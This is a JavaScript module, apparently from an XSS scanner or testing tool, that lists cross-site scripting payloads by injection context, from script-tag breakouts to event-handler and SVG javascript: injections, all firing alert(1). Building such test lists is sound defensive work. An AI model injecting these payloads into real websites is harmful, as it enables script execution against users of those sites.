const BREAKOUT = '</script><script>alert(1)</script>';

const payloads = {
  html: [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<marquee onstart=alert(1)>',
    '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click</text></a></svg>',
    '<script src="data:text/javascript,alert(1)"></script>',
  ],
  attribute: [
    '"><img src=x onerror=alert(1)>',
    '" onmouseover="alert(1)',
    '" autofocus onfocus=alert(1) x="',
    "'><svg onload=alert(1)>",
    "' onmouseover='alert(1)",
  ],
  tag: [
    '><script>alert(1)</script>',
    '><img src=x onerror=alert(1)>',
  ],
  script: [BREAKOUT],
  'script-string:single': [BREAKOUT, "';alert(1)//"],
  'script-string:double': [BREAKOUT, '";alert(1)//'],
  'script-string:backtick': [BREAKOUT, '`;alert(1)//'],
};

const extraPayloads = {};

export function setExtraPayloads(context, list) {
  extraPayloads[context] = list;
}

export function payloadsFor(context) {
  return [...(payloads[context] || payloads.html), ...(extraPayloads[context] || [])];
}
